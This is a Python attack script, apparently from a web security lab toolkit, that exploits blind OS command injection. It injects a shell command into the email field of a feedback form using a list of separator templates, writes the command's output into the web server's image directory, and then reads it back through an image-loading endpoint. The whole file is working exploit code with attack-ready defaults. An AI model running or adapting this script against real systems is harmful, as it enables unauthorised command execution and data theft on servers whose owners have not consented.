#!/usr/bin/env python3
import argparse

from ..client import Target, base_parser
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/feedback/submit")
    ap.add_argument("--param", default="email")
    ap.add_argument("--base", default="x")
    ap.add_argument("--cmd", default="whoami")
    ap.add_argument("--body", default="csrf=CSRF&name=x&email=x&subject=x&message=x")
    ap.add_argument("--outdir", default="/var/www/images")
    ap.add_argument("--file", default="output.txt")
    ap.add_argument("--read-path", default="/image")
    ap.add_argument("--read-param", default="filename")
    args = ap.parse_args()
    write = f"{args.cmd} > {args.outdir}/{args.file}"
    for template in vectors.SEPARATORS:
        value = vectors.inject(args.base, template, write)
        resp = vectors.send(args.url, args.path, args.param, value, body=args.body, session=args.session)
        print(f"wrote via {template!r}  [{resp.status_code}]")
    with Target.from_url(args.url, session=args.session, http2=False) as t:
        out = t.get(f"{args.read_path}?{args.read_param}={args.file}")
    print(f"\n===== {args.read_path}?{args.read_param}={args.file}  [{out.status_code}]")
    print(out.text)


if __name__ == "__main__":
    main()
